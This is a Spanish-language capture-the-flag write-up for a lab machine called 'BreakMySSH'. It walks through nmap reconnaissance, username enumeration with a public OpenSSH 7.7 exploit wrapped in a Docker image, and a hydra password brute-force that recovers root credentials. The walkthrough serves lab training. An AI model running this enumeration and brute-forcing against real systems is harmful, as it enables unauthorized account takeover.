# BreakMySSH

Dificultad: Muy fácil

## Reconocimiento

```bash
ping -c 1 172.17.0.2
```

> PING 172.17.0.2 (172.17.0.2) 56(84) bytes of data.\
> 64 bytes from 172.17.0.2: icmp\_seq=1 ttl=64 time=0.194 ms
>
> \--- 172.17.0.2 ping statistics ---\
> 1 packets transmitted, 1 received, 0% packet loss, time 0ms\
> rtt min/avg/max/mdev = 0.194/0.194/0.194/0.000 ms

**TTL=64** → Posible sistema Linux

Host activo y respondiendo

```
nmap -p- -sS --min-rate 5000 --open -vvv -n -Pn 172.17.0.2
```

**Puertos abiertos:**

* **22/tcp** - SSH

```
nmap -sCV -p22,80 172.18.0.2
```

**Servicios detectados:**

* 22/tcp open ssh OpenSSH 7.7 (protocol 2.0)

## Explotación

Siendo una versión tan vieja de openSSH quizás tenga alguna vulnerabilidad, y efectivamente la tiene. Podemos [enumerar los usuarios](https://www.exploit-db.com/exploits/45939) de la máquina. Nos montamos una utilidad en **Docker** y esto es lo que se consigue:

```docker
# Dockerfile
FROM python:2.7-slim

# Instalar paramiko
RUN pip install --no-cache-dir paramiko

# Copiar script
COPY 45939.py /app/45939.py
WORKDIR /app

# Hacerlo ejecutable
RUN chmod +x 45939.py

# Entrypoint: permite pasar argumentos directamente
ENTRYPOINT ["python", "45939.py"]

```

```sh
cat /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt | \
xargs -I {} sudo docker run --rm ssh-enum 172.17.0.2 {} 2>/dev/null | \
grep "\[+]"
```

> \[+] mail is a valid username\
> \[+] root is a valid username\
> \[+] news is a valid username\
> \[+] man is a valid username\
> \[+] bin is a valid username\
> \[+] games is a valid username\
> \[+] nobody is a valid username\
> \[+] lovely is a valid username\
> \[+] backup is a valid username\
> \[+] daemon is a valid username\
> \[+] proxy is a valid username

Probamos a ver si podemos encontrar alguna contraseña con **hydra**:

```
hydra -l username -P /usr/share/wordlists/seclists/Passwords/Leaked-Databases/rockyou.txt ssh://172.17.0.2
```

> \[22]\[ssh] host: 172.17.0.2 login: root password: estrella
>
> \[22]\[ssh] host: 172.17.0.2 login: lovely password: rockyou

Estos son los que he conseguido, quizás haya alguno más, pero teniendo **root** no necesitamos más.

## Escalada

Ni hace falta porque estamos ya con **root**.

> whoami
>
> root

¡Hecho!
